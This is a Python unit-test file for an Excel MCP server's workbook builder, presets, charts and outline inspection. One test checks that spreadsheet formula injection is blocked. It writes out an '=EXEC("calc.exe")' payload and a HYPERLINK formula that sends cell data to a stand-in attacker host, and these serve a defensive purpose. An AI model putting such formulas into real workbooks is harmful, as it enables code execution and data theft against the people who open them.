"""Tests for single-pass batch workbook building, presets, and outline inspection."""

from __future__ import annotations

import os
import tempfile
from typing import Any, cast
import unittest
from unittest.mock import patch
import zipfile

import openpyxl
from openpyxl.chart import AreaChart, ScatterChart
from openpyxl.xml.functions import fromstring as xml_fromstring

from excel_mcp.core.builder import SheetSpec, build_single_pass_workbook
from excel_mcp.core.calculations import FormulaSecurityError
from excel_mcp.core.data import batch_write_matrix
from excel_mcp.core.presets import PRESETS, get_preset
from excel_mcp.core.search import inspect_workbook_outline
from excel_mcp.exceptions.exception_core import SheetNotFoundError, ValidationError
from excel_mcp.tools.batch_tools import (
    build_workbook,
)


class TestBatchTools(unittest.TestCase):
    """Test suite for batch builder, presets, and lightweight outline inspection."""

    def setUp(self) -> None:
        self.temp_dir = tempfile.TemporaryDirectory()
        self._env_patch = patch.dict(os.environ, {"EXCEL_MCP_DIRS": self.temp_dir.name})
        self._env_patch.start()

    def tearDown(self) -> None:
        self._env_patch.stop()
        self.temp_dir.cleanup()

    def test_presets_exist(self) -> None:
        """Verify all standard presets exist with required styling attributes."""
        for name in ["corporate", "financial", "modern", "compact"]:
            self.assertIn(name, PRESETS)
            preset = get_preset(name)
            self.assertIn("font_name", preset)
            self.assertIn("header_fill", preset)
            self.assertIn("header_font_color", preset)
            self.assertIn("zebra_fill", preset)
            self.assertIn("currency_format", preset)

    def test_build_single_pass_workbook(self) -> None:
        """Verify single-pass workbook creation with headers, data, zebra styles, and totals."""
        wb_path = os.path.join(self.temp_dir.name, "test_report.xlsx")
        sheets = [
            {
                "name": "Revenue",
                "title": "ANNUAL REVENUE 2026",
                "headers": ["Quarter", "Target", "Actual"],
                "rows": [
                    ["Q1", 100000, 115000],
                    ["Q2", 120000, 128000],
                    ["Q3", 130000, 135000],
                ],
                "currency_columns": [1, 2],
                "auto_totals": [1, 2],
            },
            {
                "name": "Headcount",
                "headers": ["Department", "Employees"],
                "rows": [
                    ["Engineering", 45],
                    ["Sales", 30],
                    ["Marketing", 15],
                ],
                "auto_totals": [1],
            },
        ]

        result = build_single_pass_workbook(
            filename=wb_path,
            sheets=sheets,
            preset="financial",
            auto_fit=True,
        )

        self.assertEqual(result.total_rows_inserted, 6)
        self.assertEqual(len(result.sheets_created), 2)
        self.assertTrue(os.path.exists(wb_path))

        # Inspect generated workbook with openpyxl
        wb = openpyxl.load_workbook(wb_path)
        self.assertIn("Revenue", wb.sheetnames)
        self.assertIn("Headcount", wb.sheetnames)

        rev_ws = wb["Revenue"]
        # Title banner check
        self.assertEqual(rev_ws.cell(row=1, column=1).value, "ANNUAL REVENUE 2026")
        # Check auto totals formula
        # Row 1 is banner, Row 2 is blank, Row 3 is headers, Rows 4,5,6 are data, Row 7 is Total
        total_cell = rev_ws.cell(row=7, column=2)
        self.assertTrue(str(total_cell.value).startswith("=SUM(B4:B6)"))

    def test_inspect_workbook_outline(self) -> None:
        """Verify lightweight outline inspection without loading entire cell matrices."""
        wb_path = os.path.join(self.temp_dir.name, "outline_test.xlsx")
        sheets = [
            {
                "name": "DataSheet",
                "headers": ["ID", "Name", "Score"],
                "rows": [
                    [1, "Alice", 95],
                    [2, "Bob", 88],
                ],
            }
        ]
        build_single_pass_workbook(filename=wb_path, sheets=sheets, preset="modern")

        outline = inspect_workbook_outline(wb_path)
        self.assertEqual(outline.sheet_count, 1)
        self.assertEqual(outline.sheets[0].name, "DataSheet")
        self.assertIn("ID", outline.sheets[0].headers)
        self.assertIn("Score", outline.sheets[0].headers)

    def test_batch_write_matrix(self) -> None:
        """Verify atomic 2D matrix writing."""
        wb_path = os.path.join(self.temp_dir.name, "batch_test.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "Grid", "headers": ["A", "B", "C"], "rows": [[1, 2, 3]]}],
        )

        write_res = batch_write_matrix(
            filename=wb_path,
            sheet_name="Grid",
            start_cell="B5",
            data_matrix=[
                ["Data 1", 100],
                ["Data 2", 200],
            ],
        )

        self.assertEqual(write_res.rows_affected, 2)
        self.assertEqual(write_res.columns_affected, 2)
        self.assertEqual(write_res.cells_updated, 4)

        wb = openpyxl.load_workbook(wb_path)
        ws = wb["Grid"]
        self.assertEqual(ws["B5"].value, "Data 1")
        self.assertEqual(ws["C5"].value, 100)
        self.assertEqual(ws["B6"].value, "Data 2")
        self.assertEqual(ws["C6"].value, 200)

    def test_batch_write_invalid_sheet_name_raises(self) -> None:
        """Verify batch_write_matrix raises SheetNotFoundError if sheet does not exist."""
        wb_path = os.path.join(self.temp_dir.name, "missing_sheet.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "ValidSheet", "rows": [[1]]}],
        )
        with self.assertRaises(SheetNotFoundError):
            batch_write_matrix(
                filename=wb_path,
                sheet_name="NonExistentSheet",
                start_cell="A1",
                data_matrix=[[10]],
            )

    def test_formula_injection_prevention(self) -> None:
        """Verify dangerous formula patterns are rejected in batch matrix and build."""
        wb_path = os.path.join(self.temp_dir.name, "formula_sec.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "SecSheet", "rows": [[1]]}],
        )

        # 1. Reject dangerous functions in batch_write_matrix
        with self.assertRaises(FormulaSecurityError):
            batch_write_matrix(
                filename=wb_path,
                sheet_name="SecSheet",
                start_cell="A1",
                data_matrix=[['=EXEC("calc.exe")']],
            )

        # 2. Reject injection patterns in build_single_pass_workbook
        with self.assertRaises(FormulaSecurityError):
            build_single_pass_workbook(
                filename=os.path.join(self.temp_dir.name, "bad_build.xlsx"),
                sheets=[
                    {
                        "name": "Exploit",
                        "rows": [['=HYPERLINK("http://attacker.com?data=" & A1)']],
                    }
                ],
            )

    def test_outline_header_detection_with_title_banner(self) -> None:
        """Verify outline inspection detects headers on row 3 when row 1 is a title banner."""
        wb_path = os.path.join(self.temp_dir.name, "banner_outline.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "Report",
                    "title": "EXECUTIVE SUMMARY",
                    "headers": ["Department", "Budget", "Actual"],
                    "rows": [["IT", 50000, 48000]],
                }
            ],
        )

        outline = inspect_workbook_outline(wb_path)
        sheet = outline.sheets[0]
        self.assertEqual(sheet.header_row, 3)
        self.assertEqual(sheet.headers, ["Department", "Budget", "Actual"])

    def test_chart_failure_does_not_corrupt_sheet_cells(self) -> None:
        """Verify chart rendering exceptions produce warnings without polluting sheet cells."""
        wb_path = os.path.join(self.temp_dir.name, "chart_warn.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "ChartSheet",
                    "headers": ["A", "B"],
                    "rows": [[1, 2]],
                    "chart": {
                        "type": "bar",
                        "data_column": 999,
                    },  # out of bounds column
                }
            ],
        )
        self.assertTrue(os.path.exists(wb_path))
        wb = openpyxl.load_workbook(wb_path)
        ws = wb["ChartSheet"]
        for row in ws.iter_rows(values_only=True):
            for cell_val in row:
                if cell_val is not None:
                    self.assertNotIn("Chart generation error", str(cell_val))
        wb.close()

    def test_tool_wrapper_security(self) -> None:
        """Verify MCP batch tool security rejects forbidden paths."""
        res = build_workbook(
            filename="/etc/forbidden_excel.xlsx",
            sheets=[{"name": "S", "rows": [[1]]}],
        )
        self.assertEqual(res["status"], "error")
        self.assertIn("Access denied", res["message"])
        self.assertEqual(res["error_type"], "PermissionError")

    def test_build_workbook_uniform_font_override_and_navigation(self) -> None:
        """Verify uniform font overrides, <=12pt banners, and freeze/filter settings."""
        target = os.path.join(self.temp_dir.name, "uniform_arial.xlsx")
        res = build_workbook(
            filename=target,
            preset="corporate",
            font_name="Arial",
            font_size=11,
            sheets=[
                {
                    "name": "Ledger",
                    "title": "MONTHLY LEDGER",
                    "headers": ["Item", "Amount"],
                    "rows": [["Hosting", 120.0], ["Domain", 20.0]],
                    "auto_totals": [1],
                    "freeze_panes": "A4",
                    "auto_filter": True,
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        wb = openpyxl.load_workbook(target)
        ws = wb["Ledger"]
        self.assertEqual(ws["A1"].font.name, "Arial")
        self.assertLessEqual(ws["A1"].font.size, 12)
        self.assertEqual(ws["A3"].font.name, "Arial")
        self.assertEqual(ws["A3"].font.size, 11)
        self.assertEqual(ws["A4"].font.name, "Arial")
        self.assertEqual(ws["A4"].font.size, 11)
        self.assertEqual(ws["B6"].font.name, "Arial")
        self.assertEqual(ws["B6"].font.size, 11)
        self.assertEqual(ws.freeze_panes, "A4")
        self.assertEqual(ws.auto_filter.ref, "A3:B5")
        wb.close()

    def test_build_workbook_dynamic_totals_validations_and_multi_charts(self) -> None:
        """Verify per-column auto_totals aggregations, inline data_validations, and charts list."""
        target = os.path.join(self.temp_dir.name, "dynamic_report.xlsx")
        res = build_workbook(
            filename=target,
            sheets=[
                {
                    "name": "KPI",
                    "headers": ["Status", "Revenue", "Margin", "Items", "Sub"],
                    "rows": [
                        ["Open", 1000.0, 0.25, 2, 500.0],
                        ["Closed", 2000.0, 0.35, 4, 700.0],
                    ],
                    "auto_totals": {
                        "Revenue": "SUM",
                        "Margin": "AVERAGE",
                        "Items": "MAX",
                        "Sub": "SUBTOTAL",
                    },
                    "data_validations": [
                        {
                            "range": "A2:A3",
                            "type": "list",
                            "formula1": '"Open,Closed"',
                        }
                    ],
                    "charts": [
                        {
                            "type": "bar",
                            "title": "Revenue",
                            "data_column": 2,
                            "label_column": 1,
                        },
                        {
                            "type": "line",
                            "title": "Margin",
                            "data_column": 3,
                            "label_column": 1,
                            "position": "G2",
                        },
                    ],
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["charts_created"], 2)

        wb = openpyxl.load_workbook(target)
        ws = wb["KPI"]
        self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        self.assertEqual(ws["C4"].value, "=AVERAGE(C2:C3)")
        self.assertEqual(ws["D4"].value, "=MAX(D2:D3)")
        self.assertEqual(ws["E4"].value, "=SUBTOTAL(9,E2:E3)")
        self.assertEqual(len(ws.data_validations.dataValidation), 1)
        self.assertEqual(
            ws.data_validations.dataValidation[0].formula1, '"Open,Closed"'
        )
        self.assertEqual(len(ws._charts), 2)
        wb.close()

    def test_build_workbook_zero_validation_json_totals_and_failed_chart_count(
        self,
    ) -> None:
        """Verify formula1=0 validation, stringified JSON auto_totals keys, and chart count."""
        target = os.path.join(self.temp_dir.name, "edge_cases.xlsx")
        res = build_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Edges",
                    "headers": ["Item", "Qty", "Price"],
                    "rows": [["Pen", 0, 2.5], ["Book", 5, 10.0]],
                    "auto_totals": {"1": "SUM", "Price": "AVERAGE"},
                    "data_validations": [
                        {
                            "range": "B2:B3",
                            "validation_type": "whole",
                            "operator": "greaterThanOrEqual",
                            "formula1": 0,
                        }
                    ],
                    "charts": {
                        "type": "bar",
                        "title": "Bad",
                        "data_column": 999,
                    },
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["charts_created"], 0)
        self.assertTrue(res["data"]["warnings"])

        wb = openpyxl.load_workbook(target)
        ws = wb["Edges"]
        self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        self.assertEqual(ws["C4"].value, "=AVERAGE(C2:C3)")
        self.assertEqual(len(ws.data_validations.dataValidation), 1)
        self.assertEqual(ws.data_validations.dataValidation[0].formula1, "0")
        wb.close()

    def test_build_workbook_validates_sheet_specs_and_names(self) -> None:
        """Verify SheetSpec validation, sheet name rules, and duplicate sheet rejection."""
        with self.assertRaises(Exception):
            SheetSpec.model_validate({"name": "Bad", "rows": "not-a-list"})

        target = os.path.join(self.temp_dir.name, "invalid_spec.xlsx")
        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=cast(Any, [{"name": "Bad", "rows": "not-a-list"}]),
            )

        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=[{"name": "Invalid/Name", "rows": [[1]]}],
            )

        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=[
                    {"name": "Summary", "rows": [[1]]},
                    {"name": "summary", "rows": [[2]]},
                ],
            )

    def test_build_workbook_supports_scatter_and_area_charts(self) -> None:
        """Verify scatter and area charts produce accurate OOXML chart elements."""
        target = os.path.join(self.temp_dir.name, "scatter_area.xlsx")
        result = build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Metrics",
                    "headers": ["X", "Y", "AreaVal"],
                    "rows": [
                        [1, 10, 100],
                        [2, 25, 150],
                        [3, 40, 220],
                    ],
                    "charts": [
                        {
                            "type": "scatter",
                            "title": "X vs Y",
                            "label_column": 1,
                            "data_column": 2,
                        },
                        {
                            "type": "area",
                            "title": "Area Trend",
                            "label_column": 1,
                            "data_column": 3,
                        },
                    ],
                }
            ],
        )
        self.assertEqual(result.charts_created, 2)
        self.assertEqual(result.warnings, [])

        wb = openpyxl.load_workbook(target)
        ws = wb["Metrics"]
        self.assertEqual(len(ws._charts), 2)
        self.assertIsInstance(ws._charts[0], ScatterChart)
        self.assertIsInstance(ws._charts[1], AreaChart)
        wb.close()

        ns = {"c": "http://schemas.openxmlformats.org/drawingml/2006/chart"}
        with zipfile.ZipFile(target) as zf:
            chart1_root = xml_fromstring(zf.read("xl/charts/chart1.xml"))
            chart2_root = xml_fromstring(zf.read("xl/charts/chart2.xml"))

        self.assertIsNotNone(chart1_root.find(".//c:scatterChart", ns))
        self.assertIsNone(chart1_root.find(".//c:barChart", ns))
        x_formula = chart1_root.findtext(
            ".//c:scatterChart//c:xVal//c:f", namespaces=ns
        )
        y_formula = chart1_root.findtext(
            ".//c:scatterChart//c:yVal//c:f", namespaces=ns
        )
        tx_formula = chart1_root.findtext(".//c:scatterChart//c:tx//c:f", namespaces=ns)
        self.assertEqual(x_formula, "'Metrics'!$A$2:$A$4")
        self.assertEqual(y_formula, "'Metrics'!$B$2:$B$4")
        self.assertEqual(tx_formula, "'Metrics'!B1")

        self.assertIsNotNone(chart2_root.find(".//c:areaChart", ns))
        self.assertIsNone(chart2_root.find(".//c:barChart", ns))

    def test_build_workbook_warns_on_unknown_chart_type(self) -> None:
        """Verify unknown chart types emit a warning instead of falling back to BarChart."""
        target = os.path.join(self.temp_dir.name, "unknown_chart.xlsx")
        result = build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "BadChart",
                    "headers": ["Category", "Value"],
                    "rows": [["A", 10], ["B", 20]],
                    "chart": {"type": "radar", "title": "Unsupported"},
                }
            ],
        )
        self.assertEqual(result.charts_created, 0)
        self.assertEqual(len(result.warnings), 1)
        self.assertIn("Unsupported chart type", result.warnings[0])

        wb = openpyxl.load_workbook(target)
        self.assertEqual(len(wb["BadChart"]._charts), 0)
        wb.close()

    def test_build_workbook_staggers_unpositioned_chart_anchors(self) -> None:
        """Verify multiple unpositioned charts get distinct anchors while custom positions stay intact."""
        target = os.path.join(self.temp_dir.name, "staggered_anchors.xlsx")
        result = build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "MultiChart",
                    "headers": ["Month", "Rev", "Cost"],
                    "rows": [["Jan", 100, 60], ["Feb", 120, 70]],
                    "chart": {
                        "type": "bar",
                        "title": "Revenue",
                        "data_column": 2,
                        "label_column": 1,
                    },
                    "charts": [
                        {
                            "type": "line",
                            "title": "Cost",
                            "data_column": 3,
                            "label_column": 1,
                        },
                        {
                            "type": "pie",
                            "title": "Custom Placed",
                            "data_column": 2,
                            "label_column": 1,
                            "position": "J2",
                        },
                    ],
                }
            ],
        )
        self.assertEqual(result.charts_created, 3)
        self.assertEqual(result.warnings, [])

        ns = {
            "xdr": "http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing"
        }
        with zipfile.ZipFile(target) as zf:
            drawing_root = xml_fromstring(zf.read("xl/drawings/drawing1.xml"))

        anchors = [
            (
                int(anchor.findtext("xdr:from/xdr:col", namespaces=ns) or -1),
                int(anchor.findtext("xdr:from/xdr:row", namespaces=ns) or -1),
            )
            for anchor in drawing_root.findall("xdr:oneCellAnchor", ns)
        ]
        self.assertEqual(len(anchors), 3)
        # end_row=3 -> first unpositioned chart at B6 -> 0-indexed (col=1, row=5)
        self.assertEqual(anchors[0], (1, 5))
        # second unpositioned chart staggered below first in column B
        self.assertEqual(anchors[1][0], 1)
        self.assertGreater(anchors[1][1], anchors[0][1])
        # explicit position J2 -> 0-indexed (col=9, row=1)
        self.assertEqual(anchors[2], (9, 1))

    def test_build_workbook_headerless_sheet_preserves_first_data_row(self) -> None:
        """Verify charts on headerless sheets include row 1 in both values and labels."""
        target = os.path.join(self.temp_dir.name, "headerless_chart.xlsx")
        result = build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "NoHeaders",
                    "rows": [
                        ["Jan", 100, 10],
                        ["Feb", 200, 20],
                        ["Mar", 300, 30],
                    ],
                    "charts": [
                        {
                            "type": "bar",
                            "title": "Bar No Headers",
                            "label_column": 1,
                            "data_column": 2,
                        },
                        {
                            "type": "scatter",
                            "title": "Scatter No Headers",
                            "label_column": 2,
                            "data_column": 3,
                        },
                    ],
                }
            ],
        )
        self.assertEqual(result.charts_created, 2)
        self.assertEqual(result.warnings, [])

        ns = {"c": "http://schemas.openxmlformats.org/drawingml/2006/chart"}
        with zipfile.ZipFile(target) as zf:
            bar_root = xml_fromstring(zf.read("xl/charts/chart1.xml"))
            scatter_root = xml_fromstring(zf.read("xl/charts/chart2.xml"))

        bar_val = bar_root.findtext(".//c:barChart//c:val//c:f", namespaces=ns)
        bar_cat = bar_root.findtext(".//c:barChart//c:cat//c:f", namespaces=ns)
        bar_tx = bar_root.find(".//c:barChart//c:tx", ns)
        self.assertEqual(bar_val, "'NoHeaders'!$B$1:$B$3")
        self.assertEqual(bar_cat, "'NoHeaders'!$A$1:$A$3")
        self.assertIsNone(bar_tx)

        scatter_x = scatter_root.findtext(
            ".//c:scatterChart//c:xVal//c:f", namespaces=ns
        )
        scatter_y = scatter_root.findtext(
            ".//c:scatterChart//c:yVal//c:f", namespaces=ns
        )
        scatter_tx = scatter_root.find(".//c:scatterChart//c:tx", ns)
        self.assertEqual(scatter_x, "'NoHeaders'!$B$1:$B$3")
        self.assertEqual(scatter_y, "'NoHeaders'!$C$1:$C$3")
        self.assertIsNone(scatter_tx)


if __name__ == "__main__":
    unittest.main()
